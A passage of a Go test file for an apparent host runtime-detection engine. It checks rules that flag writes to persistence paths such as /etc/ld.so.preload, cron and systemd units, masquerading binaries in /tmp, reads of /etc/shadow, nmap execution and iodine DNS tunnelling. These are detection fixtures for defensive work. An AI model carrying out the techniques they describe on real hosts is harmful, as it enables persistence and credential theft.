		{"", "", "", false},
	}
	for _, tc := range cases {
		sev, mitre, ok := classifyPersistencePath(tc.path)
		if ok != tc.ok || sev != tc.sev || mitre != tc.mitre {
			t.Errorf("classifyPersistencePath(%q) = (%q, %q, %v), want (%q, %q, %v)", tc.path, sev, mitre, ok, tc.sev, tc.mitre, tc.ok)
		}
	}
	if !isPersistenceWritePath("/etc/ld.so.preload", OpenFlagWrOnly) {
		t.Error("preload write path not detected")
	}
	if !isPersistenceWritePath("/etc/cron.d/x", OpenFlagRdWr) {
		t.Error("cron rdwr path not detected")
	}
	if !isPersistenceWritePath("/etc/ld.so.preload", OpenFlagCreat) {
		t.Error("preload creat path not detected")
	}
	if isPersistenceWritePath("/etc/ld.so.preload", 0) {
		t.Error("read-only preload detected as write path")
	}
	if isPersistenceWritePath("/etc/ld.so.preload", OpenFlagPath|OpenFlagWrOnly) {
		t.Error("O_PATH preload detected as write path")
	}
	if isPersistenceWritePath("/etc/passwd", OpenFlagWrOnly) {
		t.Error("non-persistence path detected")
	}
}

func TestRulePreloadPersistence(t *testing.T) {
	writeFlags := OpenFlagWrOnly | OpenFlagCreat
	cases := []struct {
		name  string
		path  string
		flags uint32
		kind  string
		sev   models.Severity
		mitre string
	}{
		{"preload wr", "/etc/ld.so.preload", OpenFlagWrOnly, models.RuntimeKindFileOpen, models.SeverityCritical, "T1574.006"},
		{"preload rdwr creat", "/etc/ld.so.preload", OpenFlagRdWr | OpenFlagCreat, models.RuntimeKindFileOpen, models.SeverityCritical, "T1574.006"},
		{"preload empty kind", "/etc/ld.so.preload", OpenFlagWrOnly, "", models.SeverityCritical, "T1574.006"},
		{"cron", "/etc/cron.d/evil", writeFlags, models.RuntimeKindFileOpen, models.SeverityHigh, "T1053.003"},
		{"crontab", "/etc/crontab", OpenFlagWrOnly, models.RuntimeKindFileOpen, models.SeverityHigh, "T1053.003"},
		{"rc local", "/etc/rc.local", OpenFlagTrunc, models.RuntimeKindFileOpen, models.SeverityHigh, "T1037.004"},
		{"systemd", "/etc/systemd/system/evil.service", OpenFlagRdWr, models.RuntimeKindFileOpen, models.SeverityHigh, "T1543.002"},
	}
	for _, tc := range cases {
		evt := models.RuntimeEvent{Kind: tc.kind, Comm: "sh", Exe: "/usr/bin/sh", FilePath: tc.path, OpenFlags: tc.flags}
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RulePreloadPersistence {
			t.Errorf("%s: match = (%+v, %v), want %s", tc.name, got, ok, RulePreloadPersistence)
			continue
		}
		if got.Severity != tc.sev || got.MITRETechnique != tc.mitre {
			t.Errorf("%s: metadata = (%q, %q), want (%q, %q)", tc.name, got.Severity, got.MITRETechnique, tc.sev, tc.mitre)
		}
		if got.Title != "Persistence file write attempt detected" {
			t.Errorf("%s: Title = %q", tc.name, got.Title)
		}
		if !strings.Contains(got.Description, "syscall-entry") || !strings.Contains(got.Description, "write attempt") || !strings.Contains(got.Description, "intent") {
			t.Errorf("%s: Description missing syscall-entry write attempt intent: %q", tc.name, got.Description)
		}
	}

	trusted := []models.RuntimeEvent{
		{Kind: models.RuntimeKindFileOpen, Comm: "dpkg", Exe: "/usr/bin/dpkg", FilePath: "/etc/cron.d/job", OpenFlags: writeFlags},
		{Kind: models.RuntimeKindFileOpen, Comm: "apt", Exe: "/usr/bin/apt", FilePath: "/etc/ld.so.preload", OpenFlags: writeFlags},
		{Kind: models.RuntimeKindFileOpen, Comm: "apt-get", Exe: "/usr/bin/apt-get", FilePath: "/etc/systemd/system/x.service", OpenFlags: writeFlags},
		{Kind: models.RuntimeKindFileOpen, Comm: "systemd", Exe: "/usr/lib/systemd/systemd", FilePath: "/etc/rc.local", OpenFlags: writeFlags},
		{Kind: models.RuntimeKindFileOpen, Comm: "vulnfrog-agent", Exe: "/usr/local/bin/vulnfrog-agent", FilePath: "/etc/ld.so.preload", OpenFlags: writeFlags},
		{Kind: models.RuntimeKindFileOpen, Comm: "rpm", Exe: "/usr/bin/rpm", FilePath: "/etc/crontab", OpenFlags: writeFlags},
	}
	for _, evt := range trusted {
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("trusted writer matched %q: %+v", got.RuleID, evt)
		}
	}

	missingExe := models.RuntimeEvent{Kind: models.RuntimeKindFileOpen, Comm: "dpkg", FilePath: "/etc/cron.d/job", OpenFlags: writeFlags}
	if got, ok := EvaluateEvent(&missingExe); !ok || got.RuleID != RulePreloadPersistence || got.Severity != models.SeverityHigh {
		t.Errorf("missing-Exe dpkg writer = (%+v, %v), want preload persistence high", got, ok)
	}
	untrustedWriter := models.RuntimeEvent{Kind: models.RuntimeKindFileOpen, Comm: "dpkg", Exe: "/tmp/dpkg", FilePath: "/etc/cron.d/job", OpenFlags: writeFlags}
	if got, ok := EvaluateEvent(&untrustedWriter); !ok || got.RuleID != RulePreloadPersistence {
		t.Errorf("untrusted path dpkg writer = (%+v, %v), want preload persistence", got, ok)
	}

	negatives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindFileOpen, Comm: "bash", Exe: "/usr/bin/bash", FilePath: "/etc/ld.so.preload", OpenFlags: 0},
		{Kind: models.RuntimeKindFileOpen, Comm: "bash", Exe: "/usr/bin/bash", FilePath: "/etc/ld.so.preload", OpenFlags: OpenFlagPath},
		{Kind: models.RuntimeKindFileOpen, Comm: "bash", Exe: "/usr/bin/bash", FilePath: "/etc/ld.so.preload", OpenFlags: OpenFlagPath | OpenFlagWrOnly},
		{Kind: models.RuntimeKindFileOpen, Comm: "bash", Exe: "/usr/bin/bash", FilePath: "/etc/cron.d/job", OpenFlags: OpenFlagPath | OpenFlagCreat},
		{Kind: models.RuntimeKindExec, Comm: "bash", Exe: "/usr/bin/bash", FilePath: "/etc/ld.so.preload", OpenFlags: OpenFlagWrOnly},
		{Kind: models.RuntimeKindFileOpen, Comm: "ld.so", Exe: "/usr/lib/ld-linux-x86-64.so.2", FilePath: "/etc/ld.so.preload", OpenFlags: 0},
	}
	for _, evt := range negatives {
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("negative preload fixture matched %q: %+v", got.RuleID, evt)
		}
	}
}

func TestRulePreloadPersistencePrecedence(t *testing.T) {
	preload := models.RuntimeEvent{
		Kind: models.RuntimeKindFileOpen, Comm: "sshd", Exe: "/tmp/sshd",
		FilePath: "/etc/ld.so.preload", OpenFlags: OpenFlagWrOnly,
	}
	got, ok := EvaluateEvent(&preload)
	if !ok || got.RuleID != RulePreloadPersistence || got.Severity != models.SeverityCritical {
		t.Fatalf("preload critical primary = (%+v, %v), want %s critical", got, ok, RulePreloadPersistence)
	}
	matches := EvaluateAllMatchesWithAllowlist(&preload, nil)
	if len(matches) != 2 || matches[0].RuleID != RulePreloadPersistence || matches[1].RuleID != RuleProcessMasquerade {
		t.Fatalf("preload critical matches order = %+v, want [%s %s]", matches, RulePreloadPersistence, RuleProcessMasquerade)
	}

	high := models.RuntimeEvent{
		Kind: models.RuntimeKindFileOpen, Comm: "sshd", Exe: "/tmp/sshd",
		FilePath: "/etc/cron.d/evil", OpenFlags: OpenFlagWrOnly,
	}
	got, ok = EvaluateEvent(&high)
	if !ok || got.RuleID != RuleProcessMasquerade || got.Severity != models.SeverityCritical {
		t.Fatalf("high preload vs critical masquerade primary = (%+v, %v), want %s critical", got, ok, RuleProcessMasquerade)
	}
	matches = EvaluateAllMatchesWithAllowlist(&high, nil)
	if len(matches) != 2 || matches[0].RuleID != RuleProcessMasquerade || matches[1].RuleID != RulePreloadPersistence || matches[1].Severity != models.SeverityHigh || matches[1].MITRETechnique != "T1053.003" {
		t.Fatalf("high preload matches order = %+v, want [%s critical %s high T1053.003]", matches, RuleProcessMasquerade, RulePreloadPersistence)
	}
}

func TestRulePreloadPersistenceBoundaryAndTmpRename(t *testing.T) {
	writeFlags := OpenFlagWrOnly
	path63 := "/etc/systemd/system/" + strings.Repeat("a", 43)
	if len(path63) != 63 {
		t.Fatalf("fixture path length = %d, want 63", len(path63))
	}
	evt63 := models.RuntimeEvent{Kind: models.RuntimeKindFileOpen, Comm: "sh", Exe: "/usr/bin/sh", FilePath: path63, OpenFlags: writeFlags}
	if got, ok := EvaluateEvent(&evt63); !ok || got.RuleID != RulePreloadPersistence || got.Severity != models.SeverityHigh || got.MITRETechnique != "T1543.002" {
		t.Errorf("63-byte systemd path = (%+v, %v), want preload persistence high T1543.002", got, ok)
	}
	for _, p := range []string{"/etc/cron.d/.job.tmp", "/etc/systemd/system/.unit.tmp"} {
		evt := models.RuntimeEvent{Kind: models.RuntimeKindFileOpen, Comm: "sh", Exe: "/usr/bin/sh", FilePath: p, OpenFlags: writeFlags}
		if got, ok := EvaluateEvent(&evt); !ok || got.RuleID != RulePreloadPersistence || got.Severity != models.SeverityHigh {
			t.Errorf("atomic temp path %q = (%+v, %v), want preload persistence high", p, got, ok)
		}
	}
	for _, p := range []string{"/etc/.ld.so.preload.tmp", "/etc/ld.so.preload.tmp"} {
		evt := models.RuntimeEvent{Kind: models.RuntimeKindFileOpen, Comm: "sh", Exe: "/usr/bin/sh", FilePath: p, OpenFlags: writeFlags}
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("temp path %q matched %q, want FIM-only coverage", p, got.RuleID)
		}
	}
	for _, p := range []string{"etc/ld.so.preload", "./ld.so.preload", "etc/cron.d/job"} {
		evt := models.RuntimeEvent{Kind: models.RuntimeKindFileOpen, Comm: "sh", Exe: "/usr/bin/sh", FilePath: p, OpenFlags: writeFlags}
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("relative path %q matched %q, want no absolute classification", p, got.RuleID)
		}
	}
}

func TestEvaluateAllMatchesWithAllowlistOrderAndNonMutation(t *testing.T) {
	if got := EvaluateAllMatchesWithAllowlist(nil, nil); got != nil {
		t.Fatalf("nil event matches = %+v", got)
	}
	orig := models.RuntimeEvent{
		Kind:           models.RuntimeKindFileOpen,
		Comm:           "sshd",
		Exe:            "/tmp/sshd",
		FilePath:       "/etc/shadow",
		Severity:       models.SeverityInfo,
		RuleID:         "preexisting",
		RuleTitle:      "pre",
		MITRETechnique: "T0000",
	}
	evt := orig
	matches := EvaluateAllMatchesWithAllowlist(&evt, nil)
	if len(matches) != 2 || matches[0].RuleID != RuleProcessMasquerade || matches[1].RuleID != RuleCredentialAccess {
		t.Fatalf("matches = %+v, want [%s %s]", matches, RuleProcessMasquerade, RuleCredentialAccess)
	}
	if matches[0].Severity != models.SeverityCritical || matches[1].Severity != models.SeverityHigh {
		t.Errorf("match severities = (%q, %q), want critical, high", matches[0].Severity, matches[1].Severity)
	}
	if !reflect.DeepEqual(evt, orig) {
		t.Errorf("EvaluateAllMatchesWithAllowlist mutated event: %+v", evt)
	}

	unscoped := orig
	if got := EvaluateAllMatchesWithAllowlist(&unscoped, []string{"sshd"}); len(got) != 0 {
		t.Errorf("unscoped allowlist matches = %+v, want none", got)
	}
	if !reflect.DeepEqual(unscoped, orig) {
		t.Errorf("unscoped allowlist mutated event: %+v", unscoped)
	}
	scoped := orig
	if got := EvaluateAllMatchesWithAllowlist(&scoped, []string{RuleProcessMasquerade + ":/tmp/sshd"}); len(got) != 1 || got[0].RuleID != RuleCredentialAccess {
		t.Errorf("scoped masquerade allowlist matches = %+v, want only %s", got, RuleCredentialAccess)
	}
	if !reflect.DeepEqual(scoped, orig) {
		t.Errorf("scoped allowlist mutated event: %+v", scoped)
	}
	scopedCred := orig
	if got := EvaluateAllMatchesWithAllowlist(&scopedCred, []string{RuleCredentialAccess + ":/etc/shadow"}); len(got) != 1 || got[0].RuleID != RuleProcessMasquerade {
		t.Errorf("scoped credential allowlist matches = %+v, want only %s", got, RuleProcessMasquerade)
	}

	off := models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "kworker/0:1", Exe: "/tmp/nmap"}
	matches = EvaluateAllMatchesWithAllowlist(&off, nil)
	if len(matches) != 2 || matches[0].RuleID != RuleProcessMasquerade || matches[1].RuleID != RuleOffensiveTooling {
		t.Fatalf("critical tier order = %+v, want [%s %s]", matches, RuleProcessMasquerade, RuleOffensiveTooling)
	}
}

func TestEnrichCgroupUnitAndAncestors(t *testing.T) {
	for raw, want := range map[string]string{
		"1:name=systemd:/old.service\n0::/system.slice/sshd.service/session-3.scope": "sshd.service",
		"1:name=systemd:/old.service\n0::/":                                          "",
		"2:cpu:/wrong.service\n1:name=systemd:/foo.service/vulnfrog-server.service":  "vulnfrog-server.service",
		"0::/user.slice/user-42.slice/session-1.scope":                               "session-1.scope",
		"0::/abc.timer/system.slice":                                                 "abc.timer",
		"0::/init.scope":                                                             "init.scope",
		"0::/sys\x01tem.socket":                                                      "system.socket",
		"0::/" + strings.Repeat("z", 180) + ".service":                               strings.Repeat("z", 128),
	} {
		if got := parseCgroupUnit(raw); got != want {
			t.Errorf("unit for %q = %q, want %q", raw, got, want)
		}
	}
	root := t.TempDir()
	write := func(pid, name, data string) {
		t.Helper()
		dir := filepath.Join(root, pid)
		if err := os.MkdirAll(dir, 0o700); err != nil {
			t.Fatal(err)
		}
		file := filepath.Join(dir, name)
		if name == "exe" {
			if err := os.Symlink(data, file); err != nil {
				t.Fatal(err)
			}
		} else if err := os.WriteFile(file, []byte(data), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	write("10", "cgroup", "0::/system.slice/qemu-guest-agent.service\n")
	write("10", "status", "PPid:\t11\n")
	write("11", "stat", "11 (a ) tricky (name)) S 12 1 2")
	for i, exe := range []string{"/bin/sh", "/usr/bin/timeout", "/usr/sbin/qemu-ga (deleted)", "/bin/grandparent", "/bin/too-far"} {
		pid := strconv.Itoa(11 + i)
		write(pid, "status", "Name:\tfallback\nPPid:\t"+strconv.Itoa(12+i)+"\nUid:\t0 0 0 0\n")
		write(pid, "exe", exe)
	}
	evt := models.RuntimeEvent{PID: 10}
	EnrichFromProc(root, &evt)
	EnrichAncestorsFromProc(root, &evt)
	if evt.CgroupUnit != "qemu-guest-agent.service" || evt.ParentComm != "a ) tricky (name)" || evt.ParentExe != "/bin/sh" ||
		!slices.Equal(evt.AncestorExes, []string{"/bin/sh", "/usr/bin/timeout", "/usr/sbin/qemu-ga (deleted)", "/bin/grandparent"}) {
		t.Fatalf("unexpected ancestry: %+v", evt)
	}
	write("13", "status", "PPid:\t14\nUid:\t1000 0 0 0\n")
	evt = models.RuntimeEvent{PID: 11, PPID: 12}
	EnrichAncestorsFromProc(root, &evt)
	if evt.ParentComm != "fallback" || !slices.Equal(evt.AncestorExes, []string{"/usr/bin/timeout"}) {
		t.Fatalf("crossed UID boundary: %+v", evt)
	}
	write("12", "status", "PPid:\t11\nUid:\t0\n")
	evt = models.RuntimeEvent{PID: 10, PPID: 11, ParentComm: "known", ParentExe: "/bin/known"}
	EnrichAncestorsFromProc(root, &evt)
	if len(evt.AncestorExes) != 2 || evt.ParentComm != "known" || evt.ParentExe != "/bin/known" {
		t.Fatalf("cycle or overwritten parent: %+v", evt)
	}
}

func TestSuspiciousDNSConfiguredResolver(t *testing.T) {
	ctx := EvalContext{HostDNSResolvers: []string{"bad", "fe80::1%eth0", "::ffff:8.8.8.8", "2606:4700:4700::1111"}}
	for _, tc := range []struct {
		comm, exe, ip string
		wantDNS       bool
	}{
		{"vulnfrog-agent", "/tmp/beacon", "8.8.8.8", true},
		{"vulnfrog-agent", "/tmp/beacon", "1.1.1.1", true},
		{"vulnfrog-agent", "/opt/other", "1.1.1.1", true},
		{"worker", "/usr/bin/worker", "8.8.8.8", false},
		{"worker", "/usr/bin/worker", "2606:4700:4700:0::1111", false},
		{"worker", "/usr/bin/worker", "1.1.1.1", true},
		{"nginx", "/usr/sbin/nginx", "8.8.8.8", true},
		{"worker", "/usr/bin/iodine", "8.8.8.8", true},
		{"iodine", "/usr/bin/worker", "8.8.8.8", true},
	} {
		evt := models.RuntimeEvent{Kind: models.RuntimeKindNetConnect, Comm: tc.comm, Exe: tc.exe, DestIP: tc.ip, DestPort: 53}
		got := EvaluateAllMatchesWithContext(&evt, nil, ctx)
		if slices.ContainsFunc(got, func(m DetectionMatch) bool { return m.RuleID == RuleSuspiciousDNS }) != tc.wantDNS {
			t.Errorf("%s %s to %s: matches %v, want DNS=%v", tc.comm, tc.exe, tc.ip, got, tc.wantDNS)
		}
	}
	ctx.HostDNSResolvers = []string{"invalid", "1.1.1.1", "1.1.1.2", "1.1.1.3", "1.1.1.4", "1.1.1.5", "1.1.1.6", "1.1.1.7", "1.1.1.8", "1.1.1.9"}
	evt := models.RuntimeEvent{Kind: models.RuntimeKindNetConnect, Comm: "worker", DestIP: "::ffff:1.1.1.8", DestPort: 53}
	if _, ok := EvaluateEventWithContext(&evt, nil, ctx); ok {
		t.Fatal("eighth valid resolver not recognized")
	}
	evt.DestIP = "1.1.1.9"
	if got, ok := EvaluateEventWithContext(&evt, nil, ctx); !ok || got.RuleID != RuleSuspiciousDNS {
		t.Fatal("resolver beyond limit was trusted")
	}
}

func TestPrivEscOpenSSHHelpers(t *testing.T) {
	for _, name := range []string{"sshd-session", "sshd-auth"} {
		evt := models.RuntimeEvent{Kind: models.RuntimeKindPrivEsc, Comm: name, Exe: "/usr/lib/openssh/" + name}
		if m, ok := EvaluateEvent(&evt); ok {
			t.Errorf("trusted helper matched %q", m.RuleID)
		}
		evt.Exe = "/tmp/" + name
		if m, ok := EvaluateEvent(&evt); !ok || m.RuleID != RuleUnexpectedPrivEsc {
			t.Errorf("untrusted helper = %q, %v", m.RuleID, ok)
		}
	}
}

func TestEvaluateContextExceptionFallthrough(t *testing.T) {
	evt := models.RuntimeEvent{Kind: models.RuntimeKindNetConnect, Comm: "nginx", Exe: "/usr/sbin/nginx", DestPort: 53, DestIP: "8.8.8.8", Severity: models.SeverityCritical}
	ctx := EvalContext{HostID: "h", RuntimeExceptions: []models.RuntimeException{
		{ID: "one", RuleID: RuleSuspiciousOutbound, ExeGlob: evt.Exe, HostIDs: []string{"h"}, Reason: "known job"},
	}}
	got := EvaluateAllMatchesWithContext(&evt, nil, ctx)
	if len(got) != 1 || got[0].RuleID != RuleSuspiciousDNS || evt.RuleID != "" || evt.Severity != models.SeverityCritical {
		t.Fatalf("unexpected all-match result %v or mutation %+v", got, evt)
	}
	m, ex, ok := EvaluateEventWithContextDetailed(&evt, nil, ctx)
	if !ok || m.RuleID != RuleSuspiciousDNS || ex != nil || evt.Severity != m.Severity {
		t.Fatalf("surviving rule = %q, %v, %v", m.RuleID, ex, ok)
	}
	ctx.RuntimeExceptions = append(ctx.RuntimeExceptions, models.RuntimeException{ID: "two", RuleID: RuleSuspiciousDNS, ExeGlob: evt.Exe, Reason: "dns"})
	m, ex, ok = EvaluateEventWithContextDetailed(&evt, nil, ctx)
	if ok || m.RuleID != "" || ex == nil || ex.ID != "one" || evt.RuleID != "" || evt.Severity != models.SeverityInfo {
		t.Fatalf("suppressed result = %q, %v, %v, event %+v", m.RuleID, ex, ok, evt)
	}
	if matches := EvaluateAllMatchesWithContext(&evt, nil, ctx); len(matches) != 0 {
		t.Fatalf("all-match returned suppressed rules %v", matches)
	}
}

func TestEventToLogEventProvenance(t *testing.T) {
	evt := models.RuntimeEvent{CgroupUnit: "qemu-guest-agent.service", ParentComm: "a ) name", ParentExe: "/bin/sh", AncestorExes: []string{"/bin/sh", "/bin/foo,bar", "/usr/sbin/qemu-ga (deleted)"}}
	log := EventToLogEvent(evt)
	got := LogEventToRuntimeEvent(log)
	if got.ParentComm != evt.ParentComm || got.CgroupUnit != evt.CgroupUnit || got.ParentExe != evt.ParentExe || !slices.Equal(got.AncestorExes, evt.AncestorExes) {
		t.Fatalf("round trip = %+v", got)
	}
	log.Fields["ancestor_exes"] = `["/usr/sbin/qemu-ga", 1]`
	if got := LogEventToRuntimeEvent(log); got.AncestorExes != nil {
		t.Fatalf("partially decoded invalid ancestry: %v", got.AncestorExes)
	}
}

func TestDetectorOpenatNarrowAndCustom(t *testing.T) {
	paths := []string{"/tmp/trap", "/dev/shm/trap", "/memfd:trap", "/etc/custom-canary"}
	for _, file := range paths {
		covers := func(prefix string) bool { return strings.HasPrefix(file, prefix) }
		if slices.ContainsFunc(openatAllowedPrefixes(nil), covers) || !slices.ContainsFunc(openatAllowedPrefixes(paths), covers) {
			t.Errorf("unexpected base or custom coverage for %s", file)
		}
	}
}
